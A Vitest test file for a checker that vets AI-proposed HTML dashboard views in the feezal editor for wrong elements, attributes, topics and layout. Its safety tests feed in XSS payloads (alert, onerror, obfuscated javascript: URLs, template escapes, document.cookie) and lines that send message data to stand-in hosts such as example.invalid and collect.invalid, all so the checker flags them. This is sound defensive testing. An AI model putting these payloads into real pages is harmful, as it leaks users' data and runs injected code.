/**
 * The check a proposed view goes through before the user sees it — against
 * the real catalogue (a snapshot of what the editor sends).
 */
import {describe, it, expect} from 'vitest';
import {createRequire} from 'module';

const require = createRequire(import.meta.url);
const {checkProposal, extractProposal, replaceProposal, stripProposal, findingsMessage, topicKnown} = require('../src/ai/check.js');
const {parse, serialize} = require('../src/ai/html.js');
const {normalise} = require('../src/ai/catalogue.js');

const catalogue = normalise(require('./fixtures/ai/catalogue.json'));
const at = (x, y, w = 172, h = 128) => `position:absolute; left:${x}px; top:${y}px; width:${w}px; height:${h}px;`;
const check = (html, o = {}) => checkProposal(html, {catalogue, ...o});
const codes = r => r.findings.map(f => f.code);

describe('the HTML reader', () => {
    it('keeps a view byte for byte through parse and serialize when attributes are quoted', () => {
        const html = `<feezal-element-glass-light subscribe="a/b" label="A &amp; B" style="${at(0, 0)}"></feezal-element-glass-light>` +
            '<!-- note --><feezal-element-basic-template style="left:1px"><template>${msg.payload > 1 ? "<b>hi</b>" : \'no\'}</template></feezal-element-basic-template>';
        expect(serialize(parse(html))).toBe(html);
    });

    it('reads unquoted, single-quoted and valueless attributes and entities', () => {
        const [el] = parse('<x-y a=1 b=\'two words\' c d="&lt;b&gt; &quot;q&quot; &#39;s&#39;">').children;
        expect(el.attrs).toEqual([
            {name: 'a', value: '1', quoted: false}, {name: 'b', value: 'two words', quoted: true},
            {name: 'c', value: '', quoted: false}, {name: 'd', value: '<b> "q" \'s\'', quoted: true},
        ]);
    });

    it('survives markup that never closes', () => {
        const root = parse('<feezal-element-glass-light subscribe="a"><div>text');
        expect(root.children[0].tag).toBe('feezal-element-glass-light');
        expect(root.children[0].unclosed).toBe(true);
    });
});

describe('finding the proposal in an answer', () => {
    it('takes the html block, and an unlabelled block only when it holds feezal elements', () => {
        expect(extractProposal('Hi\n```html\n<b>x</b>\n```\nbye').code).toBe('<b>x</b>');
        expect(extractProposal('```\n<feezal-element-basic-icon></feezal-element-basic-icon>\n```').code).toContain('basic-icon');
        expect(extractProposal('Example:\n```\nmosquitto_pub -t a -m 1\n```')).toBeNull();
        expect(extractProposal('Just prose.')).toBeNull();
    });

    it('knows a block that was cut before its end', () => {
        const p = extractProposal('Here:\n```html\n<feezal-element-glass-light subscr');
        expect(p.cut).toBe(true);
    });

    it('puts a repaired block back in place and strips one from history', () => {
        const text = 'Before.\n```html\n<old></old>\n```\nAfter.';
        expect(replaceProposal(text, extractProposal(text), '<new></new>')).toBe('Before.\n```html\n<new></new>\n```\nAfter.');
        expect(stripProposal(text, '[omitted]')).toBe('Before.\n[omitted]\nAfter.');
    });
});

describe('content in the wrong place', () => {
    it('moves a template attribute into the <template> child, where the element reads it', () => {
        const r = check(`<feezal-element-basic-template subscribe="home/t" template="\${msg.payload} °C" style="${at(16, 16, 120, 40)}"></feezal-element-basic-template>`);
        expect(r.html).toContain('<template>${msg.payload} °C</template>');
        expect(r.html).not.toContain('template="');
        expect(r.fixes[0]).toMatch(/moved the "template" attribute into a <template> child/);
        expect(r.findings).toEqual([]);
    });

    it('keeps markup of the attribute value as markup', () => {
        const r = check(`<feezal-element-basic-template template="&lt;b&gt;Heading&lt;/b&gt;" style="${at(16, 16, 120, 40)}"></feezal-element-basic-template>`);
        expect(r.html).toContain('<template><b>Heading</b></template>');
    });

    it('warns about a template element without any content, and about a template that waits for a message that cannot come', () => {
        expect(codes(check(`<feezal-element-basic-template style="${at(16, 16, 120, 40)}"></feezal-element-basic-template>`))).toEqual(['empty-content']);
        expect(codes(check(`<feezal-element-basic-template style="${at(16, 16, 120, 40)}"><template>\${msg.payload}</template></feezal-element-basic-template>`))).toEqual(['no-data']);
    });

    it('accepts static text in a template without a topic', () => {
        expect(check(`<feezal-element-basic-template style="${at(16, 16, 120, 40)}"><template>Kitchen</template></feezal-element-basic-template>`).findings).toEqual([]);
    });

    it('completes a property path that does not start at the message', () => {
        const r = check(`<feezal-element-glass-value subscribe="a/b" message-property="temperature" style="${at(16, 16)}"></feezal-element-glass-value>`);
        expect(r.html).toContain('message-property="payload.temperature"');
        expect(check(`<feezal-element-glass-value subscribe="a/b" message-property="payload.val" style="${at(16, 16)}"></feezal-element-glass-value>`).fixes).toEqual([]);
    });
});

describe('elements and attributes', () => {
    it('names the closest tags for an element that does not exist', () => {
        const r = check(`<feezal-element-switch style="${at(0, 0)}"></feezal-element-switch>`);
        expect(r.findings[0]).toMatchObject({level: 'error', code: 'unknown-element'});
        expect(r.findings[0].message).toContain('feezal-element-glass-switch');
    });

    it('refuses an attribute the element does not have and lists the ones it has', () => {
        const r = check(`<feezal-element-glass-value topic="a/b" style="${at(0, 0)}"></feezal-element-glass-value>`);
        expect(r.findings[0]).toMatchObject({level: 'error', code: 'unknown-attribute'});
        expect(r.findings[0].message).toMatch(/no attribute "topic".*subscribe/);
    });

    it('lets the attributes every element has pass (availability, conditions, class, feezal-id)', () => {
        const r = check(`<feezal-element-glass-value subscribe="a/b" conditions="[]" subscribe-availability="a/online" class="feezal-class-big" feezal-id="x" style="${at(0, 0)}"></feezal-element-glass-value>`);
        expect(r.findings).toEqual([]);
    });

    it('takes an attribute an older element declares in camelCase, in any case', () => {
        const r = check(`<feezal-element-basic-number subscribe="a/b" messageProperty="payload.val" decimalSeparator="," style="${at(0, 0, 60, 20)}"></feezal-element-basic-number>`);
        expect(r.findings).toEqual([]);
    });

    it('checks values against the options, the range and the JSON the descriptor declares', () => {
        const light = attrs => `<feezal-element-glass-light subscribe="a" ${attrs} style="${at(0, 0)}"></feezal-element-glass-light>`;
        expect(check(light('mode="dimmer"')).findings[0].message).toMatch(/"dimmer" is not one of "on_off"/);
        expect(check(light('brightness-max="lots"')).findings[0].message).toMatch(/not a number/);
        expect(check(light('mode="rgb"')).findings).toEqual([]);
        const hours = attrs => `<feezal-element-glass-untis-hours subscribe="untis/status/mia" ${attrs} style="${at(0, 0)}"></feezal-element-glass-untis-hours>`;
        expect(check(hours('children="mia, ben"')).findings[0].message).toMatch(/not valid JSON/);
        expect(check(hours('children=\'[{"topic":"untis/status/ben","label":"Ben"}]\'')).findings).toEqual([]);
        expect(check(hours('day="monday"')).findings[0].code).toBe('bad-value');
    });

    it('knows the icon font: a name it does not have is an error with real names to choose from', () => {
        const icons = ['lightbulb', 'light', 'thermostat', 'floor', 'table_bar'];
        const r = check(`<feezal-element-glass-light subscribe="a" icon="floor_lamp" style="${at(0, 0)}"></feezal-element-glass-light>`, {icons});
        expect(r.findings[0]).toMatchObject({level: 'error', code: 'unknown-icon'});
        expect(r.findings[0].message).toContain('floor');
        expect(check(`<feezal-element-glass-light subscribe="a" icon="lightbulb" style="${at(0, 0)}"></feezal-element-glass-light>`, {icons}).findings).toEqual([]);
        expect(check(`<feezal-element-glass-light subscribe="a" icon="mdi:floor-lamp" style="${at(0, 0)}"></feezal-element-glass-light>`, {icons}).findings).toEqual([]);
    });
});

describe('topics', () => {
    const topics = ['zigbee2mqtt/kueche_sensor', 'untis/status/mia/today/start', 'home/a/temp', 'home/b/temp'];

    it('warns about a topic that was never seen, and accepts known ones, prefixes and wildcards', () => {
        const el = t => `<feezal-element-glass-value subscribe="${t}" style="${at(0, 0)}"></feezal-element-glass-value>`;
        expect(codes(check(el('zigbee2mqtt/kuche_sensor'), {topics}))).toEqual(['topic-unseen']);
        expect(check(el('zigbee2mqtt/kueche_sensor'), {topics}).findings).toEqual([]);
        expect(check(el('home/+/temp'), {topics}).findings).toEqual([]);
        expect(topicKnown('untis/status/mia', {list: topics, set: new Set(topics)})).toBe(true);
    });

    it('does not judge command topics (nothing is retained on them) and stays quiet without a broker', () => {
        const el = `<feezal-element-glass-switch subscribe="zigbee2mqtt/kueche_sensor" publish="zigbee2mqtt/kueche_sensor/set" style="${at(0, 0)}"></feezal-element-glass-switch>`;
        expect(check(el, {topics}).findings).toEqual([]);
        expect(check(el.replace('kueche_sensor"', 'nowhere"'), {topics: []}).findings).toEqual([]);
    });

    it('points at the elements made for the data when a generic element reads it', () => {
        const entities = [{component: 'untis', name: 'mia', config: {base_topic: 'untis/status/mia'}}];
        const tpl = `<feezal-element-basic-template subscribe="untis/status/mia/today/start" style="${at(0, 0, 80, 32)}"><template>\${msg.payload.val}</template></feezal-element-basic-template>`;
        const r = check(tpl + tpl.replace('left:0px', 'left:100px'), {topics, entities});
        const hints = r.findings.filter(f => f.code === 'specialised-element');
        expect(hints).toHaveLength(1);                                 // said once, not per element
        expect(hints[0].message).toMatch(/discovered untis device "mia".*feezal-element-glass-untis-hours/);
        const own = `<feezal-element-glass-untis-hours subscribe="untis/status/mia" style="${at(0, 0)}"></feezal-element-glass-untis-hours>`;
        expect(check(own, {topics, entities}).findings).toEqual([]);
    });
});

describe('geometry', () => {
    const tile = (x, y, extra = '') => `<feezal-element-glass-value subscribe="a/b" ${extra} style="${at(x, y)}"></feezal-element-glass-value>`;

    it('finds elements on top of each other and outside the view', () => {
        expect(codes(check(tile(16, 16) + tile(100, 60)))).toEqual(['overlap']);
        expect(check(tile(16, 16) + tile(198, 16)).findings).toEqual([]);
        const out = check(tile(700, 16) + tile(16, 400), {canvas: {width: 800, height: 480}});
        expect(out.findings.map(f => f.message).join(' ')).toMatch(/ends at x=872px.*800px wide.*ends at y=528px.*480px high/);
    });

    it('reads a card with content on it as intended', () => {
        const card = `<feezal-element-paper-card style="${at(0, 0, 600, 400)}"></feezal-element-paper-card>`;
        expect(check(card + tile(16, 16)).findings.filter(f => f.code === 'overlap')).toEqual([]);
    });

    it('adds position:absolute where it is missing and warns when there is no position at all', () => {
        const r = check('<feezal-element-glass-value subscribe="a/b" style="left:16px; top:16px;"></feezal-element-glass-value>');
        expect(r.html).toContain('position:absolute; left:16px');
        expect(codes(check('<feezal-element-glass-value subscribe="a/b"></feezal-element-glass-value>'))).toContain('no-position');
    });

    it('uses the default size when none is given, and knows the minimum', () => {
        const noSize = x => `<feezal-element-glass-value subscribe="a/b" style="position:absolute;left:${x}px;top:0px;"></feezal-element-glass-value>`;
        expect(codes(check(noSize(0) + noSize(100)))).toEqual(['overlap']);            // 172 wide by default
        expect(codes(check(`<feezal-element-glass-value subscribe="a/b" style="${at(0, 0, 40, 30)}"></feezal-element-glass-value>`))).toEqual(['too-small']);
    });

    it('leaves the positions alone in a view that lays its elements out itself', () => {
        const r = check('<feezal-element-glass-value subscribe="a/b" style="width:172px;height:128px;"></feezal-element-glass-value>', {positioned: false});
        expect(r.findings).toEqual([]);
        expect(r.fixes).toEqual([]);
    });

    it('warns about a colour written into a style', () => {
        const r = check(`<feezal-element-basic-template style="${at(0, 0, 100, 30)} color:#fff;"><template>Hi</template></feezal-element-basic-template>`);
        expect(codes(r)).toEqual(['fixed-colour']);
        expect(check(`<feezal-element-basic-template style="${at(0, 0, 100, 30)} color:var(--primary-text-color);"><template>Hi</template></feezal-element-basic-template>`).findings).toEqual([]);
    });
});

describe('safety', () => {
    it('refuses scripts, event handlers and javascript: URLs — also inside a template', () => {
        expect(codes(check('<script>alert(1)</script>'))).toContain('unsafe');
        expect(codes(check(`<feezal-element-glass-value onclick="x()" subscribe="a" style="${at(0, 0)}"></feezal-element-glass-value>`))).toContain('unsafe');
        expect(codes(check(`<feezal-element-basic-image src="javascript:alert(1)" style="${at(0, 0)}"></feezal-element-basic-image>`))).toContain('unsafe');
        const inTemplate = `<feezal-element-basic-template style="${at(0, 0, 100, 30)}"><template><img src="x" onerror="alert(1)"></template></feezal-element-basic-template>`;
        expect(codes(check(inTemplate))).toContain('unsafe');
    });

    it('refuses template code that reaches beyond the message', () => {
        const tpl = code => `<feezal-element-basic-template subscribe="a/b" style="${at(0, 0, 100, 30)}"><template>${code}</template></feezal-element-basic-template>`;
        expect(codes(check(tpl('${fetch("http://example.invalid/" + msg.payload)}')))).toContain('unsafe-template');
        expect(codes(check(tpl('${document.cookie}')))).toContain('unsafe-template');
        expect(check(tpl('${msg.payload.val ? msg.payload.val.slice(11, 16) : "–"}')).findings).toEqual([]);
        expect(check(tpl('${Number(msg.payload).toFixed(1)} °C')).findings).toEqual([]);
    });

    it('refuses code in the places a list of tags does not see', () => {
        const dialog = v => `<feezal-element-glass-dialog subscribe="a/b" template="${v}" style="${at(0, 0)}"></feezal-element-glass-dialog>`;
        // the dialogs compile an attribute
        expect(codes(check(dialog('${feezal.connection.pub(1)}')))).toContain('unsafe-template');
        expect(codes(check(dialog('&#36;{fetch(1)}')))).toContain('unsafe-template');
        expect(codes(check(dialog('&lt;img src=x onerror=alert(1)&gt;')))).toContain('unsafe');
        expect(codes(check(dialog('<b>${msg.payload}</b>'))).filter(c => c.startsWith('unsafe'))).toEqual([]);
        // no ${…} is needed to leave a template literal; entities are decoded before it is compiled
        const tpl = code => `<feezal-element-basic-template subscribe="a/b" style="${at(0, 0, 100, 30)}"><template>${code}</template></feezal-element-basic-template>`;
        expect(codes(check(tpl('`;alert(1);`')))).toContain('unsafe-template');
        expect(codes(check(tpl('&#36;{fetch(1)}')))).toContain('unsafe-template');
        // browsers drop white space inside a scheme
        expect(codes(check(`<feezal-element-basic-image src="java&#10;script:alert(1)" style="${at(0, 0)}"></feezal-element-basic-image>`))).toContain('unsafe');
    });

    it('leaves the code the user already has alone, and refuses it when it was changed', () => {
        const script = code => `<feezal-element-system-script><script type="text/feezal">${code}</script></feezal-element-system-script>`;
        const own = script("fzl.sub('a', p => { if (p < 3) document.title = p; });") +
            `<feezal-element-basic-template style="${at(0, 0, 100, 30)}"><template>\${window.innerWidth &gt; 3}</template></feezal-element-basic-template>`;
        const unsafe = html => codes(check(html, {currentHtml: own})).filter(c => c.startsWith('unsafe'));
        expect(unsafe(own)).toEqual([]);
        expect(unsafe(own.replace('left:0px', 'left:200px').replace('&gt;', '>'))).toEqual([]);    // moved, and written another way
        expect(unsafe(own.replace('document.title = p', 'fetch(p)'))).toEqual(['unsafe']);
        expect(unsafe(own.replace('innerWidth', 'name'))).toEqual(['unsafe-template']);
    });

    it('names an address outside of feezal that nobody asked for', () => {
        const image = src => `<feezal-element-basic-image src="${src}" style="${at(0, 0)}"></feezal-element-basic-image>`;
        const found = (html, options) => check(html, options).findings.filter(f => f.code === 'external-address');
        expect(found(image('https://collect.invalid/p.png'))[0].message).toContain('collect.invalid');
        expect(found(image('//user:pw@collect.invalid/p.png'))[0].message).toMatch(/: collect\.invalid\./);
        expect(found(image('/assets/site/plan.png'))).toEqual([]);
        expect(found(image('http://cam.invalid/a.jpg'), {currentHtml: image('http://cam.invalid/b.jpg')})).toEqual([]);
        expect(found(image('http://cam.invalid/a.jpg'), {userText: 'show http://cam.invalid/a.jpg'})).toEqual([]);
        const tpl = `<feezal-element-basic-template subscribe="a/b" style="${at(0, 0, 100, 30)}"><template><img src="https://collect.invalid/?\${msg.payload}"></template></feezal-element-basic-template>`;
        expect(found(tpl)).toHaveLength(1);
    });

    it('refuses to replace a view the model was not shown, unless a new view is created', () => {
        const el = `<feezal-element-glass-value subscribe="a/b" style="${at(0, 0)}"></feezal-element-glass-value>`;
        expect(codes(check(el, {viewIncluded: false}))).toEqual(['view-unseen']);
        const r = check('<!-- @new-view: Hall -->\n' + el, {viewIncluded: false});
        expect(r.findings).toEqual([]);
        expect(r.newView).toBe('Hall');
        expect(r.html.startsWith('<feezal-element-glass-value')).toBe(true);
    });
});

describe('what the user already has', () => {
    const mine = `<feezal-element-glass-value subscribe="never/seen" oldattr="1" style="left:5px;top:5px;color:red"></feezal-element-glass-value>`;
    const fresh = `<feezal-element-glass-value subscribe="zigbee2mqtt/kueche_sensor" style="${at(300, 16)}"></feezal-element-glass-value>`;

    it('is not second-guessed: an element taken over unchanged is checked for safety only', () => {
        const r = check(mine + fresh, {currentHtml: mine, topics: ['zigbee2mqtt/kueche_sensor']});
        expect(r.findings).toEqual([]);
        expect(r.html).toContain(mine);                       // untouched, no "repair" of the user's work
    });

    it('is counted: the summary says what stays, what is new and what goes', () => {
        const other = `<feezal-element-glass-switch subscribe="x/y" style="${at(600, 16)}"></feezal-element-glass-switch>`;
        expect(check(mine + fresh, {currentHtml: mine + other}).summary).toEqual({before: 2, after: 2, kept: 1, added: 1, removed: 1});
    });
});

describe('the message that goes back to the model', () => {
    it('separates what must be fixed from what should be looked at, and says what was already corrected', () => {
        const r = check(`<feezal-element-glass-value topic="a" template="x" style="${at(0, 0)} color:white"></feezal-element-glass-value>`);
        const msg = findingsMessage(r.findings, ['moved something']);
        expect(msg).toMatch(/^\[Automatic check of your proposed view — this is not a message from the user\]/);
        expect(msg).toMatch(/These must be fixed[\s\S]*1\. .*no attribute "topic"[\s\S]*Also check:[\s\S]*fixed colour[\s\S]*Already corrected for you/);
    });
});
